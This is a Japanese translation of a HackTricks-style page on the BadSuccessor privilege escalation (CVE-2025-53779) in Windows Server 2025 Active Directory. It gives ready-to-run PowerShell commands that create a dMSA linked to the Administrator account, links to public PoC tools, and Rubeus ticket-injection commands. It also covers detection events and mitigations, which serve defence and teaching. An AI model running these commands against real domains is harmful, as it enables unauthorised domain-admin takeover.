# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor：委任 MSA 移行の悪用による権限昇格

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

委任型マネージド サービス アカウント（**dMSA**）は、Windows Server 2025 に搭載された **gMSA** の次世代後継です。正規の移行ワークフローでは、管理者は *古い*アカウント（ユーザー、コンピューター、またはサービス アカウント）を dMSA に置き換え、権限を透過的に引き継ぐことができます。このワークフローは、`Start-ADServiceAccountMigration` や `Complete-ADServiceAccountMigration` などの PowerShell コマンドレットを通じて実行され、**dMSA オブジェクト**の 2 つの LDAP 属性に依存します：

* **`msDS-ManagedAccountPrecededByLink`** – 置き換えられる（古い）アカウントへの*DN リンク*。
* **`msDS-DelegatedMSAState`**       – 移行状態（`0` = なし、`1` = 進行中、`2` = *完了*）。<sup>[[1]](#references)</sup>

攻撃者が OU 内に**任意の** dMSA を作成し、これら 2 つの属性を直接操作できる場合、LSASS と KDC はその dMSA をリンク先アカウントの*後継*として扱います。その後、攻撃者が dMSA として認証すると、**リンク先アカウントのすべての権限を継承します**。Administrator アカウントがリンクされている場合は、**ドメイン管理者**にまで及びます。<sup>[[1]](#references)</sup>

Unit 42 は 2025 年にこの手法を **BadSuccessor** と名付けました。その後 Microsoft は、この脆弱性に **CVE-2025-53779** を割り当て、**2025 年 8 月**にセキュリティ更新プログラムをリリースしました。この手法は、未パッチの Windows Server 2025 環境や、危険な OU 委任のレビューにおいて、依然として重要です。<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

パッチ適用済みの DC でも、攻撃者が対象アカウントの移行属性にも書き込みできる場合、[両側での dMSA 移行](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch)によって対象アカウントが危険にさらされる可能性があります。これは、当初の任意の対象を狙える攻撃よりも範囲が限定されています。

### <span class="translation-source-anchor" id="attack-prerequisites"></span>攻撃の前提条件

1. **組織単位（OU）** 内でオブジェクトを作成することが*許可*されており、*かつ*次のうち少なくとも 1 つを持つアカウント：
   * `Create Child` → **`msDS-DelegatedManagedServiceAccount`** オブジェクト クラス
   * `Create Child` → **`All Objects`**（汎用作成）
2. LDAP および Kerberos へのネットワーク接続（標準的なドメイン参加シナリオ／リモート攻撃）。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>脆弱な OU の列挙

Unit 42 は、各 OU のセキュリティ記述子を解析し、必要な ACE を強調表示する PowerShell ヘルパー スクリプトを公開しました：<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

このスクリプトは内部で、`(objectClass=organizationalUnit)` を対象にページング LDAP 検索を実行し、各 `nTSecurityDescriptor` を確認して

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8`（オブジェクト クラス *msDS-DelegatedManagedServiceAccount*）

## <span class="translation-source-anchor" id="exploitation-steps"></span>悪用手順

書き込み可能な OU が特定されれば、攻撃は LDAP への 3 回の書き込みだけで実行できます。<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

レプリケーション後、攻撃者は単に `attacker_dMSA$` として**ログオン**するか、Kerberos TGT を要求できます。Windows は*置き換えられた*アカウントのトークンを構築します。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>自動化

パスワードの取得やチケット管理を含む一連のワークフロー全体を実行する、公開済みの PoC がいくつかあります。

* SharpSuccessor（C#）– [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1（PowerShell）– [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* NetExec モジュール – `badsuccessor`（Python）– [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>侵害後

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>検出とハンティング

OU で**オブジェクト監査**を有効にし、以下の Windows セキュリティイベントを監視します。<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – **dMSA** オブジェクトの作成
* **5136** – **`msDS-ManagedAccountPrecededByLink`** の変更
* **4662** – 特定の属性の変更
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – dMSA への TGT 発行

`4662`（属性の変更）、`4741`（コンピューター／サービスアカウントの作成）、`4624`（その後のログオン）を相関分析すると、BadSuccessor の活動をすばやく検出できます。**XSIAM** などの XDR ソリューションには、すぐに使えるクエリが付属しています（参考資料を参照）。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>緩和策

* Microsoft の **CVE-2025-53779** 向けセキュリティ更新プログラムを適用し、すべての Windows Server 2025 ドメインコントローラーのパッチレベルを確認してください。<sup>[[6]](#references)</sup>
* **最小権限**の原則を適用し、*サービスアカウント*の管理は信頼できる役割にのみ委任してください。
* 明示的に必要としない OU から、`Create Child` / `msDS-DelegatedManagedServiceAccount` を削除します。
* 上記のイベント ID を監視し、*Tier 0 以外*の ID による dMSA の作成や編集を検知した場合にアラートを発報します。

## <span class="translation-source-anchor" id="see-also"></span>関連項目


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [BadSuccessor: Active Directory で dMSA を悪用して権限を昇格 – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – 正常なアカウントが悪用されるとき：委任されたマネージドサービスアカウントの悪用](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [SharpSuccessorのPoC](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – ペネトレーションテストツール集](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [NetExec BadSuccessor モジュール](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [マイクロソフト セキュリティ レスポンス センター – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
